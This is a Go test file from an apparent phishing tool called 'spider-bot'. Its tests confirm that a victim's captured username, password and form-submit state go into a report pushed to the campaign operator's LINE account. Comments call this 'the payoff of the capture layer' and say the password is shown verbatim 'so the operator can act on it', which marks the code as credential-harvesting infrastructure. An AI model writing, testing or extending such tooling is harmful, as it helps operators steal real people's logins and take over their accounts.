package handlers_test

import (
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"spider-bot/internal/database"
	"spider-bot/internal/services"

	"github.com/google/uuid"
)

// TestFullReportIncludesCredentials is the payoff of the capture layer: the
// merged LINE report must carry what the victim typed, in its own section, with
// the value shown verbatim so the operator can act on it.
func TestFullReportIncludesCredentials(t *testing.T) {
	env := newTestEnv(t)
	campaignID, _ := createCampaignForRenderHelper(t, env)

	formData := `{"fields":{"username":"somchai@example.com","password":"P@ssw0rd123"},` +
		`"forms":["login"],"submitted":true,"events":9,"reason":"submit"}`

	recordID := uuid.New().String()
	if _, err := database.DB.Exec(
		`INSERT INTO data_records (id, campaign_id, ip_address, user_agent, device_info, gps_data, location,
			form_data, language, timezone, created_at)
		 VALUES (?, ?, ?, ?, '{"browser":"Safari","os":"iOS"}', '{}', '{}', ?, 'th-TH', 'Asia/Bangkok', CURRENT_TIMESTAMP)`,
		recordID, campaignID, "203.0.113.44", "test-ua", formData,
	); err != nil {
		t.Fatalf("insert record: %v", err)
	}

	// The report is addressed to the campaign owner's LINE account.
	giveOwnerLineID(t, campaignID)

	env.cfg.LINEAccessToken = "test-token"
	env.cfg.BaseURL = "https://pub.example"

	var captured map[string]interface{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		_ = json.Unmarshal(body, &captured)
		w.WriteHeader(200)
		_, _ = w.Write([]byte(`{}`))
	}))
	defer srv.Close()

	svc := services.NewNotificationService(env.cfg)
	svc.SetLineAPIURL(srv.URL)

	svc.SendFullCampaignReport(campaignID, recordID)

	text := collectMessageText(captured)
	if text == "" {
		t.Fatalf("no message text captured: %v", captured)
	}

	if !strings.Contains(text, "ข้อมูลที่เหยื่อกรอก") {
		t.Fatalf("credentials section missing from the report:\n%s", text)
	}
	if !strings.Contains(text, "P@ssw0rd123") {
		t.Fatalf("typed password missing from the report:\n%s", text)
	}
	if !strings.Contains(text, "somchai@example.com") {
		t.Fatalf("typed username missing from the report:\n%s", text)
	}
	if !strings.Contains(text, "กดส่งแล้ว") {
		t.Fatalf("submit state missing from the report:\n%s", text)
	}

	// The one-line summary near the top should name the field but never echo the
	// secret twice into the same message.
	if strings.Count(text, "P@ssw0rd123") != 1 {
		t.Fatalf("password should appear exactly once (in its section), found %d:\n%s",
			strings.Count(text, "P@ssw0rd123"), text)
	}
}

// TestFullReportWithoutCredentialsOmitsSection keeps the message clean when the
// victim never typed anything.
func TestFullReportWithoutCredentialsOmitsSection(t *testing.T) {
	env := newTestEnv(t)
	campaignID, _ := createCampaignForRenderHelper(t, env)

	recordID := uuid.New().String()
	if _, err := database.DB.Exec(
		`INSERT INTO data_records (id, campaign_id, ip_address, user_agent, device_info, gps_data, location, created_at)
		 VALUES (?, ?, ?, ?, '{"browser":"Chrome"}', '{}', '{}', CURRENT_TIMESTAMP)`,
		recordID, campaignID, "203.0.113.45", "test-ua",
	); err != nil {
		t.Fatalf("insert record: %v", err)
	}

	giveOwnerLineID(t, campaignID)

	env.cfg.LINEAccessToken = "test-token"
	env.cfg.BaseURL = "https://pub.example"

	var captured map[string]interface{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		_ = json.Unmarshal(body, &captured)
		w.WriteHeader(200)
		_, _ = w.Write([]byte(`{}`))
	}))
	defer srv.Close()

	svc := services.NewNotificationService(env.cfg)
	svc.SetLineAPIURL(srv.URL)

	svc.SendFullCampaignReport(campaignID, recordID)

	text := collectMessageText(captured)
	if strings.Contains(text, "ข้อมูลที่เหยื่อกรอก") {
		t.Fatalf("credentials section should be omitted when nothing was typed:\n%s", text)
	}
}

// giveOwnerLineID points the campaign's owner at a LINE account, which is what
// the report delivery path requires before it will push anything.
func giveOwnerLineID(t *testing.T, campaignID string) {
	t.Helper()

	var userID string
	if err := database.DB.QueryRow(
		"SELECT CAST(user_id AS TEXT) FROM campaigns WHERE id = ?", campaignID).Scan(&userID); err != nil {
		t.Fatalf("read campaign owner: %v", err)
	}
	if _, err := database.DB.Exec(
		"UPDATE users SET line_id = ? WHERE id = ?", "U_test_owner_line", userID); err != nil {
		t.Fatalf("set owner line_id: %v", err)
	}
}

// collectMessageText walks a LINE push payload and joins every text field.
func collectMessageText(payload map[string]interface{}) string {
	var b strings.Builder
	var walk func(v interface{})
	walk = func(v interface{}) {
		switch node := v.(type) {
		case string:
			b.WriteString(node)
			b.WriteString("\n")
		case []interface{}:
			for _, item := range node {
				walk(item)
			}
		case map[string]interface{}:
			for _, item := range node {
				walk(item)
			}
		}
	}
	walk(payload)
	return b.String()
}
